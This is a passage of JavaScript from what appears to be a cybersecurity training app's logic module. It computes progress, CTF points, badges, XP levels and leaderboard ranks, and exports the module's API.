      tools: 8, ccna: 74, msf: 87, burp: 93 };
    var totalSteps = 781, doneSteps = 0, completedMachines = 0;
    var byId = {}, cappedById = {}, otherDone = 0, otherComplete = false;
    machines.forEach(function (m) {
      if (!m || byId[m.id]) return;
      byId[m.id] = m;
      var seen = {}, done = 0;
      (Array.isArray(m.steps) ? m.steps.slice(0, 500) : [])
        .forEach(function (st) {
          if (!st || !st.done) return;
          var key = String(st.playbook || '') + '\u0001' +
            String(st.title || '');
          if (seen[key]) return;
          seen[key] = true; done++;
        });
      if (caps[m.id]) {
        cappedById[m.id] = Math.min(done, caps[m.id]);
        doneSteps += cappedById[m.id];
        if (done >= caps[m.id]) completedMachines++;
      } else {
        otherDone += done;
        if (done >= 72) otherComplete = true;
      }
    });
    otherDone = Math.min(otherDone, 72);
    doneSteps += otherDone;
    if (otherComplete) completedMachines++;
    function machinePercent(id) {
      return caps[id] ? Math.round(((cappedById[id] || 0) / caps[id]) * 100) : 0;
    }
    var solvedIds = Array.from(new Set(
      (Array.isArray(settings.ctfSolved) ? settings.ctfSolved : [])
        .filter(function (id) {
          return CTF_CHALLENGES.some(function (c) { return c.id === id; });
        })));
    var ctfPoints = CTF_CHALLENGES.reduce(function (sum, c) {
      return sum + (solvedIds.indexOf(c.id) !== -1 ? c.points : 0);
    }, 0);
    var anyComplete = completedMachines > 0;
    var badgeConditions = [
      doneSteps >= 1, doneSteps >= 25, doneSteps >= 50,
      doneSteps >= 100, doneSteps >= 250, anyComplete,
      machinePercent('linux') >= 50, machinePercent('famous') >= 100,
      machinePercent('defense') >= 100, machinePercent('ccna') >= 100,
      machinePercent('msf') >= 100, solvedIds.length >= 1,
      ctfPoints >= 500, ctfPoints >= 1000,
      solvedIds.length >= CTF_CHALLENGES.length,
      !!(state && state.vault && state.vault.verifier),
      machines.length >= 5
    ];
    var badgesCount = badgeConditions.filter(Boolean).length;
    var xp = doneSteps * 10 + completedMachines * 100 +
      ctfPoints * 2 + badgesCount * 50;
    var lvl = levelForXp(xp);
    return { xp: xp, level: lvl.level,
      progress_percent: Math.min(100, Math.round((doneSteps / totalSteps) * 100)),
      ctf_points: ctfPoints, badges_count: badgesCount,
      doneSteps: doneSteps, totalSteps: totalSteps,
      completedMachines: completedMachines,
      levelStartXp: lvl.levelStartXp, nextLevelXp: lvl.nextLevelXp,
      levelProgressPercent: lvl.levelProgressPercent };
  }
  function rankProfiles(profiles) {
    return (Array.isArray(profiles) ? profiles.slice() : [])
      .sort(function (a, b) {
        return (Number(b.xp) || 0) - (Number(a.xp) || 0) ||
          (Number(b.ctf_points) || 0) - (Number(a.ctf_points) || 0) ||
          (Number(b.progress_percent) || 0) -
            (Number(a.progress_percent) || 0) ||
          String(a.username || '').localeCompare(String(b.username || ''));
      })
      .map(function (profile, index) {
        return Object.assign({}, profile, { rank: index + 1 });
      });
  }

  var api = {
    PLAYBOOKS: PLAYBOOKS, playbooksFor: playbooksFor, fillIp: fillIp,
    assessService: assessService, assessServices: assessServices,
    riskScore: riskScore, parseNmapXml: parseNmapXml,
    machineProgress: machineProgress, buildReport: buildReport,
    COMMANDS: COMMANDS, searchCommands: searchCommands,
    LINUX_PLAYBOOKS: LINUX_PLAYBOOKS, LINUX_GUIDE: LINUX_GUIDE,
    FAMOUS_ATTACKS: FAMOUS_ATTACKS, FAMOUS_CATEGORIES: FAMOUS_CATEGORIES,
    famousCategoryOf: famousCategoryOf, FAMOUS_LAB_MAP: FAMOUS_LAB_MAP,
    famousLabMapOf: famousLabMapOf, famousLabSearchText: famousLabSearchText,
    CTF_CHALLENGES: CTF_CHALLENGES, hashFlag: hashFlag,
    DEFENSE_PLAYBOOKS: DEFENSE_PLAYBOOKS,
    CCNA_PLAYBOOKS: CCNA_PLAYBOOKS,
    MSF_PLAYBOOKS: MSF_PLAYBOOKS,
    BURP_PLAYBOOKS: BURP_PLAYBOOKS,
    EXTRA_I18N: EXTRA_I18N, CTF_HELP_STEPS: CTF_HELP_STEPS,
    TOOLS_CMD_STEPS: TOOLS_CMD_STEPS,
    buildProgressData: buildProgressData,
    normalizeProgressData: normalizeProgressData,
    mergeProgressData: mergeProgressData,
    buildBackup: buildBackup, parseBackup: parseBackup,
    validateUsername: validateUsername,
    validatePublicProfileText: validatePublicProfileText,
    levelForXp: levelForXp,
    computeProfileStats: computeProfileStats, rankProfiles: rankProfiles
  };
  if (typeof module !== 'undefined' && module.exports) module.exports = api;
  global.CLLogic = api;
})(typeof window !== 'undefined' ? window : globalThis);
